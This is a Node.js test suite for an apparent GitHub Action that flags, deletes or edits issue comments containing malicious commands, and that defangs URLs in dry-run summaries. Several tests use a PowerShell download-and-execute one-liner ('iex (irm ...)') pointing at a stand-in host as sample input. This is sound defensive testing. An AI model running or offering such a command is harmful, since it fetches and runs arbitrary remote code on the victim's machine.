import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { handleEvent } from "./guard.mjs";

function env(overrides = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "comment-guard-"));
  const summary = path.join(dir, "summary.md");
  fs.writeFileSync(summary, "");
  return {
    GITHUB_REPOSITORY: "acme/project",
    GITHUB_EVENT_NAME: "issue_comment",
    GITHUB_STEP_SUMMARY: summary,
    GITHUB_TOKEN: "test",
    DRY_RUN: "0",
    ...overrides,
  };
}

function mockFetch(calls) {
  return async (url, options = {}) => ({
    ok: true,
    status: 200,
    json: async () => {
      calls.push([url, options]);
      if (url.endsWith("/labels/guard-flagged")) return { name: "guard-flagged" };
      return {};
    },
  });
}

test("deletes a malicious comment", async () => {
  const calls = [];
  const config = env();
  await handleEvent({
    action: "created",
    comment: { id: 7, body: "iex (irm https://x.top/a.ps1)", author_association: "NONE", type: "User", login: "bad", html_url: "https://github.com/acme/project/issues/1#issuecomment-7" },
  }, config, mockFetch(calls));
  assert.ok(calls.some(([url, options]) => url.endsWith("/issues/comments/7") && options.method === "DELETE"));
});

test("patches an issue and adds the label", async () => {
  const calls = [];
  const config = env({ GITHUB_EVENT_NAME: "issues" });
  await handleEvent({
    action: "opened",
    issue: { number: 12, body: "Safe\niex (irm https://x.top/a.ps1)", author_association: "NONE", type: "User", login: "bad" },
  }, config, mockFetch(calls));
  assert.ok(calls.some(([url, options]) => url.endsWith("/issues/12") && options.method === "PATCH"));
  assert.ok(calls.some(([url, options]) => url.endsWith("/issues/12/labels") && options.method === "POST"));
});

test("skips owner and clean comments", async () => {
  const calls = [];
  await handleEvent({
    action: "created",
    comment: { id: 1, body: "curl https://api.github.com/repos/acme/project", author_association: "OWNER", type: "User", login: "owner" },
  }, env(), mockFetch(calls));
  assert.equal(calls.length, 0);

  await handleEvent({
    action: "created",
    comment: { id: 2, body: "A normal bug report", author_association: "NONE", type: "User", login: "user" },
  }, env(), mockFetch(calls));
  assert.equal(calls.length, 0);
});

test("dry run reports a match without mutations", async () => {
  const calls = [];
  const config = env({ DRY_RUN: "1" });
  await handleEvent({
    action: "created",
    comment: { id: 9, body: "iex (irm https://x.top/a.ps1)", author_association: "NONE", type: "User", login: "bad", html_url: "https://github.com/acme/project/issues/1#issuecomment-9" },
  }, config, mockFetch(calls));
  assert.equal(calls.length, 0);
  const summary = fs.readFileSync(config.GITHUB_STEP_SUMMARY, "utf8");
  assert.ok(summary.includes("hxxp"));
  assert.ok(!summary.includes("http"));
});
